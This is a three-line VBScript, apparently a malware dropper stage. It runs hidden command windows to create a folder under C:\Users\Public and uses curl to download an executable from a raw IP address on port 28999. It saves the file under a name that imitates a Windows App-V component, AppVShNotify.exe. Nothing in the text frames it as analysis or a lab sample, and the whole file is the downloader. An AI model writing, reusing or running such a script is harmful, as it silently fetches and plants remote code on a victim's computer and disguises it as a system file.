Set sh = CreateObject("WScript.Shell")
sh.Run "cmd /c mkdir ""C:\Users\Public\agent"" 2>nul", 0, True
sh.Run "cmd /c curl -so ""C:\Users\Public\agent\AppVShNotify.exe"" http://170.75.164.27:28999/a.exe", 0, True
